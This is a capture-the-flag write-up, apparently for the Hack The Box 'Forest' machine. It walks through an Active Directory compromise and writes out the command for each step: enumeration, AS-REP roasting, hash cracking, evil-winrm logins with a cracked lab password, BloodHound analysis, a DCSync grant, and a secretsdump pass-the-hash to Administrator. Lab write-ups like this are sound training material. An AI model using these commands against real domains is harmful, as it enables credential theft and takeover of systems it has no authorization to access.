# FOREST

Let's map the IP to a hostname

![echo "10.129.95.210   forest.htb" | sudo tee -a /etc/hosts](./immagini/1-hostname.png)

With an nmap scan we find several open ports; one of the first to test is 445. In any case, we notice from port 389 that this is a domain machine

![nmap -sVC -vv -oN scan.nmap forest.htb](./immagini/2-scan.png)

We can run enum4linux to enumerate the SMB service and we find a list of users

![enum4linux -a forest.htb.local](./immagini/3-enum4linux.png)

With this list of users we try an AS-REP Roasting attack, so we look for any user that doesn't require pre-auth, which lets us get the hash of their password. We manage to do it with the user svc-alfresco

![impacket-GetNPUsers htb.local/ -dc-ip forest.htb -no-pass -usersfile users.txt](./immagini/4-impacket.png)

We see that the hash is in krb5asrep format; with hashcat we look up which mode it corresponds to and see that it is 18200

![hashcat -hh](./immagini/5-hashcat-mode.png)

We put the hash in a txt file to crack it with hashcat using the mode we found earlier, and we find the password in cleartext

![echo '<hash>' > hash.txt](./immagini/6-hash-txt.png)\
![hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt](./immagini/7-crack-psw.png)

We log in to the target with the new credentials using evil-winrm and get the first flag

![evil-winrm -i forest.htb -u 'svc-alfresco' -p 's3rvice'](./immagini/8-user-flag.png)

Since we are dealing with AD, we use BloodHound to collect all the information, to review afterwards on our machine

![bloodhound-python -u 'svc-alfresco' -p 's3rvice' -d htb.local -ns 10.129.95.210 -c All](./immagini/9-bloodhound-info.png)

We import all the JSON files into BloodHound and look for a path to become domain admin starting from the user svc-alfresco. Our user, through inheritance, has all the privileges of the Account Operators group, which has full control (GenericAll) over the Exchange Windows Permissions group. This group can modify all the permissions (WriteDACL) over the entire domain, which contains the Users OU, which contains Domain Admins

![](./immagini/10-bloodhound-path.png)

Let's start by loading powerview.ps1 onto the target and putting our credentials into the $cred variable. Since we have full control over Exchange Windows Permissions, we add ourselves to the group so as to have all its privileges, that is, to modify the ACLs, and we grant ourselves the DCSync right, which lets us have the DC give us all the information about the users, including the password hashes

![](./immagini/11-write-ACL.png)

Now with impacket we can get the administrator's password hash

![impacket-secretsdump htb.local/svc-alfresco:s3rvice@forest.htb  -just-dc-user Administrator](./immagini/12-get-hash.png)

We use this hash to log in with evil-winrm as administrator and get the last flag

![evil-winrm -i forest.htb -u administrator -F '<hash>'](./immagini/13-root-flag.png)
